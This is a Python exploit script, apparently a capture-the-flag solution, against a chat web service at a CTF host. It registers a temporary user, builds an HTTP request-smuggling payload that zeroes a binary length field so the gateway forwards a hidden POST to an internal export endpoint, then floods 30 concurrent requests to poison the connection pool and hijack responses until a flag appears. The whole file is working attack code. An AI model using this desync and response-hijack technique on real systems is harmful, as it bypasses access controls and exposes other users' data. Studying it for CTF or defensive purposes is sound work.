import asyncio
import httpx
import secrets
import string

URL = "http://msnrevive.challs.srdnlen.it"

async def attack():
    # 1. Generate a random user
    username = "user_" + "".join(secrets.choice(string.ascii_lowercase) for _ in range(8))
    password = "password"
    
    async with httpx.AsyncClient(base_url=URL, timeout=30.0) as client:
        # 2. Setup account and session
        print(f"[*] Registering temporary user: {username}")
        await client.post("/api/auth/register", json={"username": username, "password": password})
        await client.post("/api/auth/login", json={"username": username, "password": password})
        
        cookie = client.cookies.get("session")
        headers = {
            "Content-Type": "application/x-msnmsgrp2p",
        }
        if cookie:
            headers["Cookie"] = f"session={cookie}"
        
        # 3. Construct the smuggled request
        # This request hits the backend directly, bypassing the Gateway's localhost check.
        smuggled_body = b'{"session_id":"00000000-0000-0000-0000-000000000000","format":"xml"}'
        
        smuggled_req = b"".join([
            b"POST /api/export/chat HTTP/1.1\r\n",
            b"Host: localhost\r\n",
            b"Content-Type: application/json\r\n",
            f"Content-Length: {len(smuggled_body)}\r\n".encode(),
            b"Connection: keep-alive\r\n",
            b"\r\n",
            smuggled_body
        ])
        
        # 4. Construct the desync payload
        # Offset 16 is where extractMsnTotalSize reads the LE BigUInt64. 
        # By providing 0s, the Gateway calculates Content-Length = 48 (binary header size).
        # It sends the 48 bytes + the smuggled request, but the backend sees two requests.
        body = b"\x00" * 48 + smuggled_req
        
        print(f"[*] Smuggled body length: {len(smuggled_body)} bytes")
        print("[*] Flooding concurrent requests to win the response-hijack race...")
        
        async def do_req(i):
            try:
                # We send the payload to /api/chat/event which triggers the Gateway's header modification
                resp = await client.post("/api/chat/event", content=body, headers=headers)
                text = resp.text
                if "srdnlen{" in text:
                    print(f"\n[+] SUCCESS! FLAG FOUND in response {i}:")
                    # Extract the flag from the XML log
                    print(text)
                    return True
                else:
                    # Debug print to see what's happening
                    print(f"[Req {i:02d}] Status: {resp.status_code} | Body: {text[:50].strip()}...")
            except Exception as e:
                print(f"[Req {i:02d}] Error: {e}")
            return False

        # Sending 30 requests to ensure we saturate the Gateway's maxSockets (10)
        # and poison the connection pool.
        tasks = [do_req(i) for i in range(30)]
        results = await asyncio.gather(*tasks)
        
        if not any(results):
            print("\n[-] Flag not found in this run. You may need to run it again.")

if __name__ == "__main__":
    asyncio.run(attack())